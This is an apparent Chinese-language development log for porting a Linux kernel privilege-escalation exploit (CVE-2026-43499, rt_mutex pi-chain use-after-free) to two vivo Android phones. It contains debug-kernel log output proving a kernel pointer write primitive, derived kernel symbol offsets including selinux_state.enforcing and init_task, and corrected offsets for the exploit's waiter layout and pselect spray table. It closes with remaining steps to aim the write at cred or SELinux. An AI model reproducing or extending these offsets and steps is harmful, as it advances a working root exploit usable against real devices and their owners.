- `GLCHAIN req`：requeue 前（lock/waiter/w_lock/owner/leftmost/requeue）
- `GLADJPI`：`rt_mutex_adjust_pi` 里（task/waiter/w_lock/w_prio/t_prio）
- `GLMKADDR`：`move_addr_to_kernel`（uaddr/ulen/kaddr）

#### 实测（uaf32）
```
GLCHAIN enter task=... chwalk=1 ... orig_waiter=ffffff801ca03d30        ← W @ 栈偏移 0x3d30 ✓
GLMKADDR uaddr=... ulen=110 kaddr=ffffff801ca03d58                      ← sendmsg sockaddr = W+0x28 ✓
GLADJPI task=... waiter=ffffff801ca03d30 w_lock=ffffff98b40d2000 w_prio=64 t_prio=120
```
⇒ sendmsg 落点正确（W+0x28），但 `w_lock` 不是我们写入的 `alias_lock`，
且 `w_prio=64` 异常 ⇒ **W 的栈槽在 futex 返回与 forge 之间被覆盖**（疑似 usleep 等 syscall）。
已把 waiter 的等待改为忙等（避免 syscall），待复测。

#### 意义
现在可以精确看到：链何时进入、`waiter->lock` 的真实值、`prio` 是否相等、
requeue 分支是否命中。这是本会话第一次具备稳定、可复现的内核侧观测。

### 2026-12-05 追加 17 ★★★ rt_mutex 写原语在 Y19 上被实证

#### 关键前提：forge 后不能再有任何 syscall
之前 `w_lock` 总是对不上，根因是 forge 之后 waiter 线程执行了 `printf`（= write syscall），
该 syscall 复用栈覆盖了 W。去掉后伪造立即生效：
```
GLMKADDR2 kaddr=...bd58 [16]=4142434445464748        ← 魔数到达 W+0x38
GLDUMP    wp[7]=4142434445464748                     ← W->lock == 魔数
GLADJPI   w_lock=4142434445464748
```

#### 写原语验证（PoC：内核里给 rt_mutex_dequeue 加魔数门控跳过）
```
GLADJPI  waiter=ffffff801a3abd30 w_lock=fffffff85c3ac000 w_prio=0 t_prio=120
GLCHAIN req lock=fffffff85c3ac000 owner=(null) leftmost=fffffff85c3ac100 requeue=1
GLFAKE dequeue skipped waiter=ffffff801a3abd30 node=ffffff801a3abe60
GLADJPI  ... w_prio=120 t_prio=115
GLCHAIN req ... requeue=1
GLFAKE dequeue skipped waiter=ffffff801a3abd30 node=fffffff85c3ac100   ← node 变成 fake_waiter！
```
`node` = `W->tree_entry.__rb_parent_color`。它从"栈垃圾 0x...3e60"变成
"我们的 fake_waiter 0x...c100"，**证明 `rt_mutex_enqueue` 在内核里执行了
`rb_link_node(W, fake_waiter, &fake_waiter->rb_left)`**——即内核按我们的意愿写入了指针。

链还连续执行了 3 次（主线程的 sched_setattr 循环），随后崩在 chain+0x300（fake 链继续行走）。

#### 结论
- 写原语**可行**，路径为：伪造 `W->lock` → 链进入 requeue → `rt_mutex_enqueue` 把 W 链进我们控制的树。
- 未修改内核上唯一障碍：`rt_mutex_dequeue` 的 `RB_EMPTY_NODE(W)` 判断
  （需要 `W->__rb_parent_color == W`），而 forge 用的 sendmsg 会覆盖 W+0。
- 另一个发现：`rb_insert_color_cached` 要求 fake_waiter 的 `__rb_parent_color` 为 **1**
  （黑色 + 空父），否则走向空父节点崩溃（已修）。

#### 调试/恢复手段（重要）
- 调试内核插桩：GLCHAIN / GLADJPI / GLDUMP / GLMKADDR / GLMKADDR2 / GLFAKE
- **eMMC 卡死时用 `echo b > /proc/sysrq-trigger` 强制重启**（不经过 /data 同步）即可恢复
- boot 备份：`labs/backup/y19_boot_backup.img`（md5 ac79c0a1e514f7af258949497482742e）
- 恢复方式：fastboot flash boot（设备 bootloop 时会自动进 fastboot）

---

## 2026-12-05 总结：GhostLock 移植的最终技术状态

详细分析与全部日志见 **`docs/GHOSTLOCK_缺口分析_2026-12-05.md`**（551 行）。

### 一句话结论
CVE-2026-43499 的 **rt_mutex pi-chain 写原语已在真机内核上完整验证可行**；
**Y76s（MT6833）可利用，Y19（MT6768）因栈布局不可利用**。

### 已验证的能力（按链条顺序）

| # | 能力 | 证据 |
|---|---|---|
| 1 | EDEADLK UAF，`pi_blocked_on` 残留 | kprobe 实证；`rt_mutex_cleanup_proxy_lock` 只在非 top-waiter 时摘除 |
| 2 | 无 root 泄露 `mm_struct` | KernelSnitch：Y76s 上 `FOUND`，同进程双跑地址一致 |
| 3 | 链触发（contender / sched_setattr）| `GLCHAIN enter` 两种 chwalk 均实测 |
| 4 | `W->lock` 伪造 | sendmsg 落点 = W+0x28（**forge 后不能有任何 syscall**，否则栈被覆盖）|
| 5 | 链进入 fake lock 的 requeue | `GLCHAIN req requeue=1 owner=null leftmost=fake_waiter` |
| 6 | 绕过 `rt_mutex_dequeue` | `RB_EMPTY_NODE`（12/12 干净返回）或 `parent=fake_waiter`（21 轮）|
| 7 | `rt_mutex_enqueue` 写入 | `W` 的 `__rb_parent_color` 被改成 `fake_waiter` |
| 8 | **自我泄露 W 的内核栈地址** | 读自己页得到 `fake.left = 0xffffff801d21bd30`，设备不崩 |

### 两设备的栈布局（决定性差异）

| | Y19 MT6768 | **Y76s MT6833** |
|---|---|---|
| `futex_wait_requeue_pi` | 独立函数 | 内联进 `do_futex` |
| waiter `W` 栈偏移 | 0x3d30 | **0x3ce0** |
| select `bits` | 0x3cb0 | 0x3cb0 |
| **W − bits** | 0x80（超出可写区 0x78）| **0x30（在可写区内）** |
| `rb_node` 可写 | ❌ | ✅ |
| `lock` 可写 | ✅（sendmsg）| ✅（pselect）|
| **可利用性** | ❌ | ✅ |

### Y76s 的 pselect 参数（实测验证）
`SLIDE_PSELECT_WORD_SHIFT = 6`（= 0x30/8）→ waiter_word 0–8 可放置
（`rb_parent_color`/`rb_right`/`rb_left`/`task`/`lock`/`prio`），仅 `deadline` 不可写。

### 已推导的内核偏移（Y76s）
| 符号 | 相对 KIMAGE_TEXT_BASE |
|---|---|
| `init_task` | 0x2676000 |
| `anon_pipe_buf_ops` | 0x1b39498 |
| `kmalloc_caches` | 0x1c7d9f0 |
| `selinux_blob_sizes` | 0x1c7eaf8 |
| `ashmem_misc` | 0x2591728 |
| `selinux_state.enforcing` | 0x1e0e36c |
| `remove_waiter` | 0x244048 |
| `rt_mutex_adjust_prio_chain` | 0x2431c8 |

### 剩余工程量（Y76s 侧）
1. 把 fake_lock 放到**已知内核地址**（参考项目做法：KernelSnitch mm_struct 页 + skb 喷溅）；
2. 用 pselect（shift=6）写 `W+0x00 = W`（W 由自我泄露得到）与 `W+0x38 = fake_lock`；
3. 链完整执行后把 `rt_mutex_enqueue` 的写入目标换成 cred / selinux。

### 调试基建（可复用）
- **调试内核**（Y19）：`GLCHAIN`/`GLADJPI`/`GLDUMP`/`GLMKADDR2`/`GLSIM`/`GLBASE` 插桩
- 构建：桌面 `/home/desktop/k68/y19_new/src/vivo_y19` + `cross-aarch64` + `clang-r383902`
- 刷机：`magiskboot repack` → `dd` 到 boot（mmcblk0p35）或 `fastboot flash boot`
- **救砖**：bootloop 时设备自动进 fastboot；eMMC 卡死用 `echo b > /proc/sysrq-trigger`
- boot 备份：`labs/backup/y19_boot_backup.img`（md5 ac79c0a1e514f7af258949497482742e）
- 线性基址：`trigchain` 触发链后读 dmesg 的 `GLBASE`（仅调试内核）

---

## 2026-12-05 补充：参考项目 target.h 的三处关键错误（已定位并修正）

### 错误 1：`rt_mutex_waiter` 字段偏移错 0x20
Y76s `remove_waiter` 反汇编 `ldr x8,[x22,#56]` ⇒ `waiter.lock @ 0x38`，
但参考项目 target.h 写的是 **0x58**（`task` 同理 0x30 vs 0x50）。

修正（已应用到 `/tmp/gl_port`）：
```
FAKE_WAITER_TASK_OFF             0x50 → 0x30
FAKE_WAITER_LOCK_OFF             0x58 → 0x38
FAKE_WAITER_PI_TREE_ENTRY_OFF    0x28 → 0x18
FAKE_WAITER_TREE_PRIO_OFF        0x18 → 0x40
FAKE_WAITER_TREE_DEADLINE_OFF    0x20 → 0x48
FAKE_WAITER_WAKE_STATE_OFF       0x60 → 0x58
FAKE_WAITER_WW_CTX_OFF           0x68 → 0x50
```

### 错误 2：`slide.c` 的 pselect word 表编码了同一套错误布局
`{10, SLIDE_INIT_TASK, "task"}, {11, fake_lock, "lock"}` → 正确应为 word **6 / 7**。

修正后（配合 `SLIDE_PSELECT_WORD_SHIFT=6`）实测：
```
cannot place 只剩 deadline(9) / ww_ctx(10) / wake_state(11)   ← 非关键字段
rb_parent_color / rb_right / rb_left / pi_tree / task / lock / prio 全部可写 ✅
```

### 错误 3（结论性）：此前"Y76s pselect 不可行"的判断是错的
| 之前 | 实际 |
|---|---|
| Y76s pselect 结构性不可行 | ❌ 可行（`W−bits=0x30`，远在 0x78 之内）|
| task/lock 不可写 | ❌ 是 word 编号错 4 位 |
| Y19 不可行 | ✅ 仍然成立（`W−bits=0x80 > 0x78`）|

### 当前 Y76s 状态
- pselect 可写 waiter 的全部关键字段 ✅
- 参考实现仍在链阶段崩溃，原因是 payload 页布置（`prepare_kernel_page`）的其余常量未修正 ⏳
- 建议的简化：我们的链不需要 `fake_task`（实测 `owner=null` 即可干净返回），
  所以 payload 只需 `fake_lock` + `fake_waiter` 两段，
  可省掉 `ROOT_TASK_GROUP`/`TASK_TASK_GROUP` 等难推导的数据符号。
